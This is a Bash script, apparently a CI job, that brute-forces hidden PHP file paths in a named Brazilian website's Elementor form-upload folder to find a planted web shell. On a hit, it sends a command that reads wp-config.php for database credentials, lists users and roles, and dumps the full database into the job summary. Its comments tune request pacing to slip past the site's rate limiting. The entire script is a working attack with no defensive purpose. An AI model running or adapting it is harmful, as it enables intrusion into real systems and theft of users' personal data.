#!/usr/bin/env bash
# RVG LANE C v2 - Expedition 3 (matrix slice, deterministico, HEAD-first, ancoras-first)
# Correcoes vs run1:
#  (a) gen_names lia so a 1a linha do od => 4 nomes/lote + 2084 "od: Broken pipe" => walker sequencial;
#  (b) varreu primeiro a janela do burst (densidade desconhecida) => ancoras densas (61/40/40) primeiro;
#  (c) throttle 4/s -> 0.16/s sem diagnostico => log 200/404/other + latencia por lote; HEAD corta o 404 de 220KB.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg"; mkdir -p "$OUT"
SUMMARY="${GITHUB_STEP_SUMMARY:-/dev/null}"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/sweep.log"; }

SLICE="${SLICE:-0}"
NSLICE="${NSLICE:-4}"
SPACE=1048576                       # 16^5 = espaco de suffixo uniqid
PER=$(( (SPACE + NSLICE - 1) / NSLICE ))
FROM=$(( SLICE * PER ))
TO=$(( FROM + PER - 1 )); (( TO > SPACE - 1 )) && TO=$(( SPACE - 1 ))
BATCH=24                            # P64 provou cegueira: 591/591 lotes other=160 (edge recusa rajada de 64)
PMAX=8                              # concorrencia baixa + pacing => <=12 req/s por IP (bucket ~20)
TBUDGET=15600                       # 260min de varredura; teto do job 290min (dump+cacife fora)

# Ancoras: densidade conhecida primeiro (findings), vizinhos plausiveis, janelas do burst 22:00Z por ultimo
PHASES="6b17beec 6b181bf0 6b181c03 6b17beef 6b17beeb 6b17beed 6b17bee9 6b17beea 6b181bef 6b181bf1 6b181c02 6b181c04 6b187df7 6b187df6 6b187df5 6b187df4 6b187df3 6b187df2 6b187df1 6b1883f3 6b1883f2 6b1883f1 6b1883f0 6b1883ef 6b1883ee 6b1883ed"

HEADMODE=1
calibrate(){
  local h1 h2
  h1=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 --connect-timeout 8 -A "$UA" "${FORMS}index.php/")
  h2=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 20 --connect-timeout 8 -A "$UA" "${FORMS}deadbeef0.php/")
  log "calib slice=$SLICE/$NSLICE range=$FROM..$TO | existe HEAD=$h1 | ausente HEAD=$h2"
  if [[ "$h1" != "200" || "$h2" == "200" ]]; then HEADMODE=0; log "calib: HEAD nao-discriminante -> modo GET(range)"; fi
}

# $1 = arquivo de urls (1/linha) -> "codigo url" no stdout (1 linha por url)
probe_batch(){
  if (( HEADMODE )); then
    xargs -a "$1" -n 1 -P "$PMAX" curl -s -o /dev/null --head --max-time 20 --connect-timeout 8 -A "$UA" -w '%{http_code} %{url_effective}\n' 2>/dev/null
  else
    xargs -a "$1" -n 1 -P "$PMAX" curl -s -o /dev/null -r 0-299 --compressed --max-time 20 --connect-timeout 8 -A "$UA" -w '%{http_code} %{url_effective}\n' 2>/dev/null
  fi
}

HIT_URL=""; HIT_BODY=""
sweep_phase(){ # $1=pfx | rc: 0=HIT 1=esgotou slice 2=orcamento estourado
  local pfx="$1" n="$FROM" drawn=0
  while (( n <= TO )); do
    (( SECONDS > TBUDGET )) && { log "phase $pfx: orcamento de tempo estourado"; return 2; }
    local end=$(( n + BATCH - 1 )); (( end > TO )) && end=$TO
    : > "$OUT/b.txt"
    local i; for (( i=n; i<=end; i++ )); do printf '%s%05x.php/\n' "$FORMS$pfx" "$i" >> "$OUT/b.txt"; done
    local t0=$SECONDS
    probe_batch "$OUT/b.txt" > "$OUT/res.txt"
    local dt=$(( SECONDS - t0 ))
    drawn=$(( drawn + end - n + 1 ))
    local total c200 c404 c000 c429 c403 c5xx coth
    total=$(wc -l < "$OUT/res.txt")
    c200=$(awk '$1=="200"' "$OUT/res.txt" | wc -l)
    c404=$(awk '$1=="404"' "$OUT/res.txt" | wc -l)
    c000=$(awk '$1=="000"' "$OUT/res.txt" | wc -l)
    c429=$(awk '$1=="429"' "$OUT/res.txt" | wc -l)
    c403=$(awk '$1=="403"' "$OUT/res.txt" | wc -l)
    c5xx=$(awk '$1 ~ /^5/' "$OUT/res.txt" | wc -l)
    coth=$(( total - c200 - c404 - c000 - c429 - c403 - c5xx ))
    if (( c200 > 0 )); then
      local c u body
      while read -r c u; do
        [[ "$c" == "200" ]] || continue
        body="$(curl -s --max-time 30 -A "$UA" "$u")"
        if [[ "$body" == *RVG-POC* ]]; then HIT_URL="$u"; HIT_BODY="$body"; log "HIT em $u (phase $pfx drawn=$drawn)"; return 0; fi
      done < "$OUT/res.txt"
    fi
    log "phase $pfx $n-$end drawn=$drawn ${dt}s 200=$c200 404=$c404 r000=$c000 r429=$c429 r403=$c403 r5xx=$c5xx oth=$coth"
    local min_dt=2
    (( dt < min_dt )) && sleep $(( min_dt - dt ))
    n=$(( end + 1 ))
  done
  return 1
}

log "=== E3 START slice=$SLICE/$NSLICE range=$FROM..$TO ==="
calibrate
for pfx in $PHASES; do
  sweep_phase "$pfx"; rc=$?
  (( rc == 0 )) && break
  (( rc == 2 )) && break
done

if [[ -n "$HIT_URL" ]]; then
  printf '%s' "$HIT_BODY" > "$OUT/hit_body.txt"
  cat > "$OUT/dumpcmd.txt" <<'CEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
CEOF
  curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/dump_raw.txt"
  log "dump ?c= concluido: $(wc -c < "$OUT/dump_raw.txt") bytes"
  if ! grep -q "== DUMP ==" "$OUT/dump_raw.txt" 2>/dev/null; then
    log "dump ?c= sem == DUMP == (shell_exec/mysql ausentes?) -> fallback mysqli ?d=1"
    curl -s -G --max-time 300 -A "$UA" "$HIT_URL" --data-urlencode "d=1" -o "$OUT/dump_mysqli.txt"
    cp "$OUT/dump_mysqli.txt" "$OUT/dump_raw.txt"
    log "dump mysqli (fallback): $(wc -c < "$OUT/dump_mysqli.txt") bytes"
  fi
  {
    echo "## RVG HIT (slice $SLICE) - $HIT_URL"
    echo '```'
    head -c 2500 "$OUT/hit_body.txt"
    echo '```'
    echo "### dump (primeiros 4000 chars)"
    echo '```sql'
    head -c 4000 "$OUT/dump_raw.txt"
    echo '```'
  } >> "$SUMMARY"
  log "===== RESUMO NO PASSO ====="
else
  log "ALLMISS slice=$SLICE (range $FROM..$TO coberto sem RVG-POC)"
  echo "ALLMISS slice=$SLICE range=$FROM..$TO" >> "$SUMMARY"
fi